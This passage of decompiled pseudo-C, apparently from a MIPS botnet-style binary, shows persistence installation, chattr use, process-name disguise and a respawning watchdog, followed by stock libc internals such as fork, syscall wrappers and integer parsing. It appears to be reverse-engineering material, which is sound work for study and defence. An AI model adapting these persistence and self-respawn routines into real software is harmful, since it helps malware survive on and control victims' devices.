            pcVar12 = local_30 + sVar5;
          } while ((int)pcVar12 < local_2c);
        }
        bVar1 = true;
LAB_00039574:
        close(iVar16);
        if (!bVar1) goto LAB_00039474;
        if (*(int *)(puVar2 + 0x4c54) == 0) {
          *(int *)(puVar2 + 0x4c54) = *piVar13;
        }
        piVar13 = piVar13 + 1;
        (*local_34)();
      }
    }
    close(iVar6);
  }
  puVar2 = PTR_PTR_0008ff24;
  if (*(int *)(PTR_PTR_0008ff24 + 0x4c54) == 0) {
    *(undefined4 *)(PTR_PTR_0008ff24 + 0x4c54) = *(undefined4 *)PTR_g_install_candidates_0009018c;
  }
  nd_persist_install();
  nt_persist_init();
  puVar3 = PTR_PTR_0008ff24;
  if (*(int *)(puVar2 + 0x4c54) != 0) {
    snprintf(PTR_PTR_0008ff24 + 0x7160,0x100,(char *)((int)pFVar17 + -0x5494));
    pcVar11 = puVar3 + 0x7160;
    sVar7 = snprintf((char *)local_20d8,0x200,PTR_DAT_0008ffd0 + -0x5490,pcVar11,pcVar11);
    for (puVar19 = (undefined4 *)(PTR_PTR_0008ff24 + -0x718); (char *)*puVar19 != (char *)0x0;
        puVar19 = puVar19 + 1) {
      pFVar10 = (FILE *)open((char *)*puVar19,0x109,0x1a4);
      if (pFVar10 != (FILE *)0xffffffff) {
        local_38 = pFVar10;
        write((int)pFVar10,local_20d8,sVar7);
        close((int)local_38);
      }
    }
    local_20d8[3] = (char *)0x0;
    local_20d8[0] = PTR_DAT_0008ffd0 + -0x547c;
    local_20d8[1] = PTR_DAT_0008ffd0 + -0x5464;
    local_20d8[2] = PTR_DAT_0008ffd0 + -0x5468;
    ppcVar14 = local_20d8;
    do {
      puVar2 = PTR_DAT_0008ffd0;
      pFVar10 = (FILE *)*ppcVar14;
      if (pFVar10 == (FILE *)0x0) {
        iVar6 = access(PTR_DAT_0008ffd0 + -0x6fc0,1);
        pFVar10 = (FILE *)(puVar2 + -0x6fc0);
        if (iVar6 != 0) goto LAB_00039650;
        break;
      }
      local_38 = pFVar10;
      iVar6 = access((char *)pFVar10,1);
      ppcVar14 = ppcVar14 + 1;
      pFVar10 = local_38;
    } while (iVar6 != 0);
    do_chattr_bin_constprop_0(pFVar10);
LAB_00039650:
    if (puVar3[0x7160] != '\0') {
      _Var8 = getppid();
      _Var9 = fork();
      if ((_Var9 < 1) && (_Var9 != -1)) {
        setsid();
        prctl(0xf,PTR_DAT_0008ffd0 + -0x63dc);
        iVar6 = 0;
        do {
          iVar16 = iVar6 + 1;
          close(iVar6);
          iVar6 = iVar16;
        } while (iVar16 != 0x40);
        while( true ) {
          do {
            sleep(0x3c);
            iVar6 = kill(_Var8,0);
          } while (iVar6 == 0);
          iVar6 = access(puVar3 + 0x7160,1);
          iVar16 = 0;
          if (iVar6 != 0) goto LAB_00039778;
          _Var9 = fork();
          if (_Var9 == 0) break;
          if (0 < _Var9) {
            _Var8 = _Var9;
          }
        }
        local_20d8[1] = (undefined *)0x0;
        local_20d8[0] = pcVar11;
        execv(pcVar11,local_20d8);
        iVar16 = 1;
LAB_00039778:
        _exit(iVar16);
      }
    }
  }
  pFVar10 = fopen64(PTR_DAT_0008ffd0 + -0x5458,
                    PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3514);
  if (pFVar10 == (FILE *)0x0) goto LAB_000397f0;
  pcVar11 = PTR_DAT_0008ffd0 + -0x544c;
  piVar13 = (int *)PTR_g_block_domains_00090220;
  do {
    iVar6 = *piVar13;
    piVar13 = piVar13 + 1;
    if (iVar6 == 0) {
      fclose(pFVar10);
LAB_000397f0:
      iVar6 = *(int *)PTR_g_debug_mode_00090224;
      swarm_shm_init();
      piVar13 = (int *)PTR_DAT_00090148;
      p_Var15 = *(__pid_t **)(PTR_DAT_00090148 + -0x7d98);
      if (p_Var15 == (__pid_t *)0x0) {
LAB_0003998c:
        *(undefined4 *)(PTR_PTR_0008ff24 + 0x7260) = 1;
        return 1;
      }
      _Var8 = getpid();
      *p_Var15 = _Var8;
      pcVar11 = acStack_10d8;
      *(undefined4 *)(*(int *)((int)piVar13 + -0x7d98) + 0x1c) = 1;
      sVar5 = readlink((char *)(__s + -0xaa4),pcVar11,0xfff);
      __s = local_20d8;
      if (sVar5 < 1) goto LAB_0003998c;
      acStack_10d8[sVar5] = '\0';
      snprintf((char *)__s,0x1000,(char *)((int)&pFVar17[-0x8f]._offset + 4),puVar18 + -0x5d94);
      iVar16 = access((char *)__s,1);
      if (iVar16 != 0) {
        pcVar12 = pcVar11;
        if (puVar4[-0x6d94] != '\0') {
          pcVar12 = puVar4 + -0x6d94;
        }
        snprintf((char *)__s,0x1000,(char *)((int)&pFVar17[-0x8f]._offset + 4),pcVar12);
      }
      pFVar17 = (FILE *)0x0;
      puVar18 = (undefined *)0x6;
      while (_Var8 = fork(), _Var8 != 0) {
        if (0 < _Var8) {
          *(__pid_t *)(*(int *)((int)piVar13 + -0x7d98) + (int)pFVar17 * 4 + 4) = _Var8;
        }
        pFVar17 = (FILE *)((int)&pFVar17->_flags + 1);
        if (pFVar17 == (FILE *)0x6) {
          if (iVar6 != 0) {
            fprintf(*(FILE **)PTR_stderr_000901c4,PTR_DAT_0008ffd0 + -0x5430,6,iVar6);
          }
          goto LAB_0003998c;
        }
      }
      pFVar10 = pFVar17;
      swarm_child_loop(pFVar17,pcVar11,__s);
    }
    local_38 = pFVar10;
    fprintf(pFVar10,pcVar11,iVar6);
    pFVar10 = local_38;
  } while( true );
}

// ---- persist_install @ 000399cc ----

undefined4 persist_install(void)

{
  int iVar1;
  undefined4 uVar2;
  statvfs64 sStack_68;
  
  iVar1 = get_self_path();
  if ((iVar1 == 0) ||
     ((iVar1 = statvfs(PTR_DAT_0008ffd0 + -0x5410,&sStack_68), iVar1 == 0 &&
      ((sStack_68.f_flag & 1) != 0)))) {
    uVar2 = 0;
  }
  else {
    uVar2 = persist_install_part_0();
  }
  return uVar2;
}

// ---- persist_verify_health @ 00039a64 ----

void persist_verify_health(void)

{
  int iVar1;
  undefined4 *puVar2;
  
  iVar1 = get_self_path();
  puVar2 = (undefined4 *)PTR_g_install_candidates_0009018c;
  while( true ) {
    if (iVar1 == 0) {
      return;
    }
    if ((char *)*puVar2 == (char *)0x0) break;
    iVar1 = access((char *)*puVar2,0);
    puVar2 = puVar2 + 1;
  }
  persist_install();
  return;
}

// ---- persist_init @ 00039af8 ----

undefined4 persist_init(void)

{
  undefined4 uVar1;
  
  if (*(int *)(PTR_PTR_0008ff24 + 0x7260) == 0) {
    uVar1 = persist_install();
    return uVar1;
  }
  persist_verify_health();
  return 1;
}

// ---- __malloc_atfork @ 00043b20 ----

void __malloc_atfork(int param_1)

{
  if (param_1 < 0) {
    wrlock();
    return;
  }
  if (param_1 != 0) {
    *(undefined4 *)PTR___malloc_lock_000906fc = 0;
    return;
  }
  __unlock(PTR___malloc_lock_000906fc);
  return;
}

// ---- connect @ 00045880 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = __syscall_cp(0x104a,__fd,__addr,__len,0,0,0);
  iVar2 = __syscall_ret(uVar1);
  return iVar2;
}

// ---- recvfrom @ 00047a34 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  undefined4 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0x1050,__fd,__buf,__n,__flags,__addr,__addr_len);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}

// ---- sendto @ 00048958 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  undefined4 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0x1054,__fd,__buf,__n,__flags,__addr,__addr_len);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}

// ---- socket @ 00048b5c ----
int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  syscall(0);
  iVar1 = __syscall_ret(0x1057,__type,__protocol);
  return iVar1;
}

// ---- execve @ 00048e80 ----

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfab;
  }
  else {
    uVar2 = 0xfffff055;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- fork @ 00049174 ----
__pid_t fork(void)

{
  char cVar1;
  int iVar2;
  int *piVar3;
  int iVar4;
  undefined4 *puVar5;
  undefined4 *puVar6;
  int iVar7;
  int iVar8;
  undefined4 in_HW_ULR;
  undefined1 auStack_a8 [128];
  
  dummy(0xffffffff);
  __block_app_sigs(auStack_a8);
  cVar1 = PTR___libc_00090698[3];
  if ('\0' < cVar1) {
    dummy(0xffffffff);
    __inhibit_ptc();
    puVar5 = (undefined4 *)(PTR_PTR_0008ff24 + -0x464);
    puVar6 = (undefined4 *)(PTR_PTR_0008ff24 + -0x438);
    do {
      if (*(int *)*puVar5 != 0) {
        __lock();
      }
      puVar5 = puVar5 + 1;
    } while (puVar6 != puVar5);
    __malloc_atfork(0xffffffff);
    __tl_lock();
  }
  iVar4 = getHWRegister(in_HW_ULR);
  iVar8 = *(int *)(iVar4 + -0x7068);
  iVar2 = _Fork();
  piVar3 = __errno_location();
  iVar7 = *piVar3;
  if ('\0' < cVar1) {
    if (iVar2 == 0) {
      for (; iVar8 != iVar4 + -0x7070; iVar8 = *(int *)(iVar8 + 8)) {
        *(undefined4 *)(iVar8 + 0x10) = 0xffffffff;
      }
      puVar5 = *(undefined4 **)PTR___vmlock_lockptr_000907a4;
      if (puVar5 != (undefined4 *)0x0) {
        *puVar5 = 0;
        puVar5[1] = 0;
      }
    }
    __tl_unlock();
    __malloc_atfork(iVar2 == 0);
    puVar5 = (undefined4 *)(PTR_PTR_0008ff24 + -0x464);
    puVar6 = (undefined4 *)(PTR_PTR_0008ff24 + -0x438);
    do {
      if (*(undefined4 **)*puVar5 != (undefined4 *)0x0) {
        if (iVar2 == 0) {
          **(undefined4 **)*puVar5 = 0;
        }
        else {
          __unlock();
        }
      }
      puVar5 = puVar5 + 1;
    } while (puVar6 != puVar5);
    __release_ptc();
    dummy(iVar2 == 0);
  }
  __restore_sigs(auStack_a8);
  dummy(iVar2 == 0);
  if (iVar2 < 0) {
    *piVar3 = iVar7;
  }
  return iVar2;
}

// ---- poll @ 00049770 ----

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
  undefined4 uVar1;
  int iVar2;
  
  uVar1 = __syscall_cp(0x105c,__fds,__nfds,__timeout,0,0,0);
  iVar2 = __syscall_ret(uVar1);
  return iVar2;
}

// ---- kill @ 00049ab8 ----

int kill(__pid_t __pid,int __sig)

{
  int iVar1;
  undefined4 uVar2;
  int in_a3;
  
  syscall(0);
  if (in_a3 == 0) {
    uVar2 = 0xfc5;
  }
  else {
    uVar2 = 0xfffff03b;
  }
  iVar1 = __syscall_ret(uVar2);
  return iVar1;
}

// ---- sscanf @ 0004bdf8 ----

int sscanf(char *__s,char *__format,...)

{
  int iVar1;
  undefined4 in_a2;
  undefined4 in_a3;
  undefined4 local_res8;
  undefined4 local_resc;
  
  local_res8 = in_a2;
  local_resc = in_a3;
  iVar1 = vsscanf(__s,__format,&local_res8);
  return iVar1;
}

// ---- FUN_0004c2d0 @ 0004c2d0 ----

undefined1 * FUN_0004c2d0(void)

{
  char cVar1;
  int *piVar2;
  int in_v1;
  uint uVar3;
  undefined1 *puVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  int in_t1;
  char *pcVar8;
  uint uVar9;
  int unaff_s1;
  undefined1 *puVar10;
  int unaff_s3;
  undefined1 *puVar11;
  undefined1 *puVar12;
  undefined1 *puVar13;
  int in_stack_00000018;
  char *in_stack_00000280;
  int in_stack_00000288;
  int in_stack_0000028c;
  int *in_stack_00000330;
  int in_stack_00000334;
  int in_stack_00000338;
  
  while ((*in_stack_00000280 == in_v1 && (in_stack_00000280[1] == in_v1))) {
    in_t1 = in_t1 + 1;
    in_stack_00000280 = in_stack_00000280 + 2;
  }
  puVar12 = (undefined1 *)(in_t1 - unaff_s3);
  if (0x7fffffff - in_stack_00000288 < (int)puVar12) {
LAB_0004ccb4:
    piVar2 = __errno_location();
    iVar7 = 0x4f;
  }
  else {
    iVar7 = 0x97e50;
    if (unaff_s1 != 0) {
      out(unaff_s1,unaff_s3,puVar12);
      iVar7 = in_stack_00000018;
    }
    if (puVar12 == (undefined1 *)0x0) {
      uVar9 = (int)in_stack_00000280[1] - 0x30;
      if ((uVar9 < 10) && (in_stack_00000280[2] == '$')) {
        in_stack_00000280 = in_stack_00000280 + 3;
        in_stack_0000028c = 1;
      }
      else {
        in_stack_00000280 = in_stack_00000280 + 1;
        uVar9 = 0xffffffff;
      }
      while( true ) {
        uVar3 = (int)*in_stack_00000280 - 0x20;
        if ((0x1f < uVar3) || ((0x12889U >> (uVar3 & 0x1f) & 1) == 0)) break;
        in_stack_00000280 = in_stack_00000280 + 1;
      }
      if (*in_stack_00000280 == 0x2a) {
        if (((int)in_stack_00000280[1] - 0x30U < 10) && (in_stack_00000280[2] == '$')) {
          *(undefined4 *)(in_stack_00000338 + in_stack_00000280[1] * 4 + -0xc0) = 10;
          puVar10 = *(undefined1 **)(in_stack_00000334 + in_stack_00000280[1] * 8 + -0x17c);
          in_stack_00000280 = in_stack_00000280 + 3;
          in_stack_0000028c = 1;
LAB_0004c41c:
          if ((int)puVar10 < 0) {
            puVar10 = (undefined1 *)-(int)puVar10;
          }
          goto LAB_0004c42c;
        }
        if (in_stack_0000028c == 0) {
          puVar10 = (undefined1 *)0x0;
          if (unaff_s1 != 0) {
            puVar10 = *(undefined1 **)*in_stack_00000330;
            *in_stack_00000330 = (int)((int *)*in_stack_00000330 + 1);
          }
          in_stack_00000280 = in_stack_00000280 + 1;
          goto LAB_0004c41c;
        }
      }
      else {
        puVar10 = (undefined1 *)getint(&stack0x00000280);
        iVar7 = in_stack_00000018;
        if ((int)puVar10 < 0) goto LAB_0004ccb4;
LAB_0004c42c:
        if (*in_stack_00000280 == '.') {
          if (in_stack_00000280[1] == '*') {
            if (((int)in_stack_00000280[2] - 0x30U < 10) && (in_stack_00000280[3] == '$')) {
              *(undefined4 *)(in_stack_00000338 + in_stack_00000280[2] * 4 + -0xc0) = 10;
              puVar13 = *(undefined1 **)(in_stack_00000334 + in_stack_00000280[2] * 8 + -0x17c);
              in_stack_00000280 = in_stack_00000280 + 4;
            }
            else {
              if (in_stack_0000028c != 0) goto LAB_0004c568;
              puVar13 = (undefined1 *)0x0;
              if (unaff_s1 != 0) {
                puVar13 = *(undefined1 **)*in_stack_00000330;
                *in_stack_00000330 = (int)((undefined4 *)*in_stack_00000330 + 1);
              }
              in_stack_00000280 = in_stack_00000280 + 2;
            }
          }
          else {
            in_stack_00000280 = in_stack_00000280 + 1;
            puVar13 = (undefined1 *)getint(&stack0x00000280);
            iVar7 = in_stack_00000018;
          }
        }
        else {
          puVar13 = (undefined1 *)0xffffffff;
        }
        uVar3 = 0;
        do {
          pcVar8 = in_stack_00000280;
          uVar6 = uVar3;
          if (0x39 < (int)*pcVar8 - 0x41U) goto LAB_0004c568;
          in_stack_00000280 = pcVar8 + 1;
          uVar3 = (uint)*(byte *)(uVar6 * 0x3a + *(int *)(iVar7 + -0x7e80) + (int)*pcVar8 + -0x2e39)
          ;
        } while (uVar3 - 1 < 8);
        if (uVar3 != 0) {
          if (uVar3 == 0x1b) {
            if (uVar9 != 0xffffffff) goto LAB_0004c568;
LAB_0004c530:
            in_stack_00000018 = iVar7;
            if (unaff_s1 == 0) goto LAB_0004c274;
          }
          else {
            if (uVar9 != 0xffffffff) {
              *(uint *)(in_stack_00000338 + uVar9 * 4) = uVar3;
              goto LAB_0004c530;
            }
            if (unaff_s1 == 0) {
              return (undefined1 *)0x0;
            }
            pop_arg(&stack0x00000270,uVar3,in_stack_00000330);
          }
          uVar9 = (uint)*pcVar8;
          if ((uVar6 != 0) && ((uVar9 & 0xf) == 3)) {
            uVar9 = uVar9 & 0xffffffdf;
          }
          if (uVar9 - 0x41 < 0x38) {
            puVar12 = (undefined1 *)
                      (*(code *)(*(int *)(*(int *)(in_stack_00000018 + -0x7e80) + -0x2f08 +
                                         (uVar9 - 0x41) * 4) + in_stack_00000018))();
            return puVar12;
          }
          iVar7 = *(int *)(in_stack_00000018 + -0x7e80);
          puVar11 = &stack0x00000240 + -unaff_s3;
          puVar4 = puVar11;
          if ((int)puVar11 < (int)puVar13) {
            puVar4 = puVar13;
          }
          if ((int)puVar4 < -0x80000000) {
            puVar12 = puVar4;
            if ((int)puVar4 < (int)puVar10) {
              puVar12 = puVar10;
            }
            if ((int)puVar12 <= 0x7fffffff - in_stack_00000288) {
              pad(unaff_s1,0x20,puVar12,puVar4);
              out(unaff_s1,iVar7 + -0x2f44,0);
              pad(unaff_s1,0x30,puVar12,puVar4);
              pad(unaff_s1,0x30,puVar4,puVar11);
              out(unaff_s1,unaff_s3,puVar11);
              pad(unaff_s1,0x20,puVar12,puVar4);
              goto LAB_0004c274;
            }
          }
          goto LAB_0004ccb4;
        }
      }
    }
    else {
LAB_0004c274:
      if (*in_stack_00000280 != '\0') {
        do {
          cVar1 = *in_stack_00000280;
          if (cVar1 == '\0') break;
          in_stack_00000280 = in_stack_00000280 + 1;
        } while (cVar1 != '%');
        puVar12 = (undefined1 *)FUN_0004c2d0();
        return puVar12;
      }
      if (unaff_s1 != 0) {
        return puVar12 + in_stack_00000288;
      }
      if (in_stack_0000028c == 0) {
        return (undefined1 *)0x0;
      }
      iVar7 = 10;
      while (iVar5 = *(int *)(in_stack_00000338 + in_stack_0000028c * 4), iVar5 != 0) {
        pop_arg(in_stack_00000334 + in_stack_0000028c * 8,iVar5,in_stack_00000330);
        in_stack_0000028c = in_stack_0000028c + 1;
        if (in_stack_0000028c == iVar7) {
          return (undefined1 *)0x1;
        }
      }
      while (*(int *)(in_stack_00000338 + in_stack_0000028c * 4) == 0) {
        in_stack_0000028c = in_stack_0000028c + 1;
        if (in_stack_0000028c == 10) {
          return (undefined1 *)0x1;
        }
      }
    }
LAB_0004c568:
    piVar2 = __errno_location();
    iVar7 = 0x16;
  }
  *piVar2 = iVar7;
  return (undefined1 *)0xffffffff;
}

// ---- vsscanf @ 0004e4c8 ----

int vsscanf(char *__s,char *__format,__gnuc_va_list __arg)

{
  FILE *__s_00;
  int iVar1;
  undefined1 auStack_a0 [32];
  undefined *local_80;
  char *local_74;
  undefined4 local_54;
  char *local_4c;
  
  __s_00 = (FILE *)memset(auStack_a0,0,0x90);
  local_80 = PTR_LAB_0009076c + -0x1c00;
  local_54 = 0xffffffff;
  local_74 = __s;
  local_4c = __s;
  iVar1 = vfscanf(__s_00,__format,__arg);
  return iVar1;
}

// ---- __intscan @ 00052dcc ----

undefined8
__intscan(int param_1,uint param_2,int param_3,undefined4 param_4,uint param_5,uint param_6)

{
  bool bVar1;
  char cVar2;
  longlong lVar3;
  ulonglong uVar4;
  ulonglong uVar5;
  ulonglong uVar6;
  undefined *puVar7;
  byte *pbVar8;
  uint uVar9;
  int *piVar10;
  int iVar11;
  uint uVar12;
  byte *pbVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  undefined *puVar17;
  uint uVar18;
  uint uVar19;
  uint local_2c;
  
  uVar6 = CONCAT44(param_5,param_6);
  if ((param_2 < 0x25) && (param_2 != 1)) {
    do {
      pbVar8 = *(byte **)(param_1 + 4);
      if (pbVar8 == *(byte **)(param_1 + 0x68)) {
        uVar9 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar8 + 1;
        uVar9 = (uint)*pbVar8;
      }
    } while ((uVar9 == 0x20) || (uVar9 - 9 < 5));
    if ((uVar9 == 0x2b) || (uVar9 == 0x2d)) {
      pbVar8 = *(byte **)(param_1 + 4);
      uVar15 = -(uint)(uVar9 == 0x2d);
      if (pbVar8 == *(byte **)(param_1 + 0x68)) {
        uVar9 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar8 + 1;
        uVar9 = (uint)*pbVar8;
      }
    }
    else {
      uVar15 = 0;
    }
    if (param_2 == 0) {
      if (uVar9 == 0x30) {
LAB_000530c0:
        pbVar8 = *(byte **)(param_1 + 4);
        if (pbVar8 == *(byte **)(param_1 + 0x68)) {
          uVar9 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar8 + 1;
          uVar9 = (uint)*pbVar8;
        }
        if ((uVar9 | 0x20) == 0x78) {
          pbVar8 = *(byte **)(param_1 + 4);
          if (pbVar8 == *(byte **)(param_1 + 0x68)) {
            uVar9 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar8 + 1;
            uVar9 = (uint)*pbVar8;
          }
          puVar17 = PTR_DAT_0008ffd0 + -0x230f;
          uVar14 = (uint)(byte)puVar17[uVar9];
          if (0xf < uVar14) {
            if (*(int *)(param_1 + 0x70) < 0) {
              if (param_3 != 0) {
                param_5 = 0;
                param_6 = 0;
                goto LAB_00052fc4;
              }
            }
            else {
              if (param_3 != 0) {
                *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -2;
                param_6 = 0;
                param_5 = 0;
                goto LAB_00052fc4;
              }
              *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
            }
            __shlim(param_1,uVar14,0,0);
            param_6 = 0;
            param_5 = 0;
            goto LAB_00052fc4;
          }
LAB_00053114:
          iVar11 = 3;
          param_2 = 0x10;
        }
        else {
          puVar17 = PTR_DAT_0008ffd0 + -0x230f;
          uVar14 = (uint)(byte)puVar17[uVar9];
          iVar11 = 5;
          if (param_2 != 0) goto LAB_00053114;
          param_2 = 8;
        }
        cVar2 = PTR_DAT_0008ffd0[iVar11 + -0x2320];
        if (uVar14 < param_2) {
LAB_00053134:
          uVar18 = (uint)cVar2;
          uVar9 = 0;
          do {
            pbVar8 = *(byte **)(param_1 + 4);
            uVar9 = uVar9 << (uVar18 & 0x1f) | uVar14;
            if (pbVar8 == *(byte **)(param_1 + 0x68)) {
              uVar14 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar8 + 1;
              uVar14 = (uint)*pbVar8;
            }
            puVar7 = PTR___shgetc_00090924;
            uVar14 = (uint)(byte)puVar17[uVar14];
            if (param_2 <= uVar14) {
              uVar4 = (ulonglong)uVar9;
              goto LAB_00053334;
            }
          } while (uVar9 < 0x8000000);
          uVar19 = 0;
          if ((uVar18 & 0x20) == 0) {
            uVar16 = 0xffffffff >> (uVar18 & 0x1f);
            local_2c = -2 << (~uVar18 & 0x1f) | uVar16;
          }
          else {
            local_2c = 0xffffffff >> (uVar18 & 0x1f);
            uVar16 = 0;
          }
          if ((uVar16 != 0) || (uVar9 <= local_2c)) {
            do {
              if ((uVar18 & 0x20) == 0) {
                uVar19 = (uVar9 >> 1) >> (~uVar18 & 0x1f) | uVar19 << (uVar18 & 0x1f);
                pbVar8 = *(byte **)(param_1 + 4);
                uVar14 = uVar14 | uVar9 << (uVar18 & 0x1f);
                if (pbVar8 != *(byte **)(param_1 + 0x68)) goto LAB_000533c8;
LAB_0005342c:
                uVar12 = (*(code *)puVar7)(param_1);
                uVar9 = uVar14;
              }
              else {
                pbVar8 = *(byte **)(param_1 + 4);
                uVar19 = uVar9 << (uVar18 & 0x1f);
                if (pbVar8 == *(byte **)(param_1 + 0x68)) goto LAB_0005342c;
LAB_000533c8:
                *(byte **)(param_1 + 4) = pbVar8 + 1;
                uVar12 = (uint)*pbVar8;
                uVar9 = uVar14;
              }
              uVar14 = (uint)(byte)puVar17[uVar12];
              uVar4 = CONCAT44(uVar19,uVar9);
              if (param_2 <= uVar14) goto LAB_00053334;
            } while ((uVar19 <= uVar16) && ((uVar19 != uVar16 || (uVar9 <= local_2c))));
          }
          goto LAB_0005324c;
        }
LAB_000537e8:
        uVar4 = 0;
      }
      else {
        if (9 < (byte)PTR_DAT_0008ffd0[uVar9 - 0x230f]) goto LAB_00052f6c;
        if (9 < uVar9 - 0x30) goto LAB_000537e8;
LAB_00053048:
        puVar17 = PTR_DAT_0008ffd0 + -0x230f;
        uVar14 = 0;
        while( true ) {
          pbVar8 = *(byte **)(param_1 + 4);
          uVar14 = (uVar14 * 10 + uVar9) - 0x30;
          if (pbVar8 == *(byte **)(param_1 + 0x68)) {
            uVar9 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar8 + 1;
            uVar9 = (uint)*pbVar8;
          }
          uVar18 = uVar9 - 0x30;
          if (9 < uVar18) break;
          if (0x19999998 < uVar14) {
            uVar9 = uVar14 * 5 >> 0x1f | ((uint)(uVar14 * 5 < uVar14 * 4) + (uVar14 >> 0x1e)) * 2;
            uVar14 = uVar14 * 10;
            uVar19 = (int)uVar18 >> 0x1f;
LAB_00053570:
            uVar16 = uVar14 + uVar18;
LAB_00053574:
            pbVar8 = *(byte **)(param_1 + 4);
            uVar14 = (uint)(uVar16 < uVar14) + uVar9 + uVar19;
            uVar5 = CONCAT44(uVar14,uVar16);
            if (pbVar8 == *(byte **)(param_1 + 0x68)) {
              uVar12 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar8 + 1;
              uVar12 = (uint)*pbVar8;
            }
            uVar18 = uVar12 - 0x30;
            uVar19 = (int)uVar18 >> 0x1f;
            uVar9 = uVar16 * 5 >> 0x1f |
                    ((uint)(uVar16 * 5 < uVar16 * 4) + (uVar16 >> 0x1e | uVar14 * 4) + uVar14) * 2;
            uVar4 = CONCAT44(uVar14,uVar16);
            if (9 < uVar18) goto LAB_00053334;
            if ((0x19999999 < uVar14) || ((uVar14 == 0x19999999 && (0x99999999 < uVar16))))
            goto LAB_00053610;
            uVar14 = uVar16 * 10;
            if (~uVar19 < uVar9) goto LAB_00053610;
            if (uVar9 == ~uVar19) goto LAB_00053780;
            goto LAB_00053570;
          }
        }
        uVar4 = (ulonglong)uVar14;
      }
LAB_00053334:
      if (-1 < *(int *)(param_1 + 0x70)) goto LAB_000532c4;
LAB_000532d8:
      uVar9 = (uint)(uVar4 >> 0x20);
      uVar14 = (uint)uVar4;
      uVar6 = uVar4;
      if ((uVar9 < param_5) || ((param_5 == uVar9 && (uVar14 < param_6)))) {
LAB_000532e0:
        uVar18 = uVar15 ^ (uint)uVar6;
        uVar9 = uVar15 ^ (uint)(uVar6 >> 0x20);
LAB_000532e8:
        param_6 = uVar18 - uVar15;
        param_5 = (uVar9 - uVar15) - (uint)(uVar18 < param_6);
      }
      else {
        if (((param_6 & 1) == 0) && (bVar1 = uVar15 == 0, uVar15 = 0xffffffff, bVar1)) {
LAB_00053684:
          piVar10 = __errno_location();
          bVar1 = param_6 == 0;
          *piVar10 = 0x22;
          param_6 = param_6 - 1;
          param_5 = param_5 - bVar1;
          goto LAB_00052fc4;
        }
        if (uVar9 <= param_5) {
          if (uVar9 != param_5) goto LAB_000532e0;
          uVar18 = uVar15 ^ uVar14;
          if (uVar14 <= param_6) {
            uVar9 = uVar15 ^ uVar9;
            goto LAB_000532e8;
          }
        }
        piVar10 = __errno_location();
        *piVar10 = 0x22;
      }
      goto LAB_00052fc4;
    }
    if (param_2 == 0x10) {
      if (uVar9 == 0x30) goto LAB_000530c0;
      uVar14 = (uint)(byte)PTR_DAT_0008ffd0[uVar9 - 0x230f];
      if (uVar14 < 0x10) goto LAB_00052ec0;
    }
    else {
      uVar14 = (uint)(byte)PTR_DAT_0008ffd0[uVar9 - 0x230f];
      if (uVar14 < param_2) {
        if (param_2 == 10) {
          if (uVar9 - 0x30 < 10) goto LAB_00053048;
          goto LAB_000537e8;
        }
LAB_00052ec0:
        puVar17 = PTR_DAT_0008ffd0 + -0x230f;
        if ((param_2 - 1 & param_2) == 0) {
          cVar2 = PTR_DAT_0008ffd0[(param_2 * 0x17 >> 5 & 7) - 0x2320];
          goto LAB_00053134;
        }
        uVar9 = 0;
        do {
          pbVar8 = *(byte **)(param_1 + 4);
          uVar9 = param_2 * uVar9 + uVar14;
          if (pbVar8 == *(byte **)(param_1 + 0x68)) {
            uVar14 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar8 + 1;
            uVar14 = (uint)*pbVar8;
          }
          puVar7 = PTR___shgetc_00090924;
          uVar14 = (uint)(byte)puVar17[uVar14];
          if (param_2 <= uVar14) {
            uVar4 = (ulonglong)uVar9;
            goto LAB_00053334;
          }
          lVar3 = (ulonglong)uVar9 * (ulonglong)param_2;
        } while (uVar9 < 0x71c71c7);
        do {
          uVar4 = lVar3 + (ulonglong)uVar14;
          pbVar8 = *(byte **)(param_1 + 4);
          uVar9 = (uint)(uVar4 >> 0x20);
          if (pbVar8 == *(byte **)(param_1 + 0x68)) {
            uVar14 = (*(code *)puVar7)(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar8 + 1;
            uVar14 = (uint)*pbVar8;
          }
          uVar14 = (uint)(byte)puVar17[uVar14];
          lVar3 = (uVar4 & 0xffffffff) * (ulonglong)param_2;
          uVar19 = (uint)lVar3;
          uVar18 = (uint)((ulonglong)lVar3 >> 0x20);
          if (param_2 <= uVar14) goto LAB_00053334;
          if ((uVar9 != 0) &&
             ((int)((ulonglong)param_2 * (ulonglong)uVar9 + (ulonglong)uVar18 >> 0x20) != 0)) break;
          iVar11 = uVar9 * param_2 + uVar18;
          lVar3 = CONCAT44(iVar11,uVar19);
        } while ((iVar11 != -1) || (lVar3 = CONCAT44(iVar11,uVar19), uVar19 <= ~uVar14));
LAB_0005324c:
        pbVar8 = *(byte **)(param_1 + 0x68);
        do {
          while( true ) {
            pbVar13 = *(byte **)(param_1 + 4);
